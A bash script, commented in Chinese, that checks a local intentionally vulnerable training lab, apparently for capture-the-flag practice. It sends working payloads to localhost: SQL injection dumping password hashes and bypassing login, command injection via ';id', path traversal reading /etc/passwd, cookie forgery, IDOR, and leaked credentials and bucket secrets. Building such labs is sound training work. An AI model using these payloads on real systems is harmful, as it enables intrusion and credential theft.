#!/usr/bin/env bash
# 快速驗證 lab 各情境是否可用（需先 docker compose up -d）。
set -u
VULN=${VULN:-http://127.0.0.1:8080}
INTERNAL=${INTERNAL:-http://127.0.0.1:9000}
LS=${LS:-http://127.0.0.1:4566}
ok=0; fail=0
check() { # name expected substring actual
  if [[ "$3" == *"$2"* ]]; then echo "[PASS] $1"; ok=$((ok+1));
  else echo "[FAIL] $1 (got: ${3:0:80})"; fail=$((fail+1)); fi
}

check "vuln-web up" "vuln-web shop" "$(curl -s -m 5 "$VULN/")"
check "SQLi UNION" "admin" "$(curl -s -m 5 "$VULN/search?q='%20UNION%20SELECT%201,username,0,password_hash%20FROM%20users--%20-")"
check "IDOR note" "FLAG{id_the_data_leak_is_easy}" "$(curl -s -m 5 "$VULN/note/2")"
check "cookie forgery" "FLAG{you_are_admin_via_cookie_forgery}" "$(curl -s -m 5 -H 'Cookie: session_role=admin' "$VULN/admin")"
check "cmd injection" "uid=0" "$(curl -s -m 5 "$VULN/ping?host=127.0.0.1;id")"
check "path traversal" "root:x:0" "$(curl -s -m 5 "$VULN/file?name=../../etc/passwd")"

check "internal health" "ok" "$(curl -s -m 5 "$INTERNAL/health")"
check "internal debug leak" "DB_PASS" "$(curl -s -m 5 "$INTERNAL/debug")"
check "internal SQLi" "session_role=admin" "$(curl -s -i -m 5 -X POST "$INTERNAL/login" --data-urlencode "username=admin'-- " --data-urlencode "password=x")"

check "S3 public leak" "FLAG{s3_public_bucket_leak}" "$(curl -s -m 5 "$LS/company-backups/db/secret.txt")"

echo "----"
echo "pass=$ok fail=$fail"
[[ $fail -eq 0 ]]
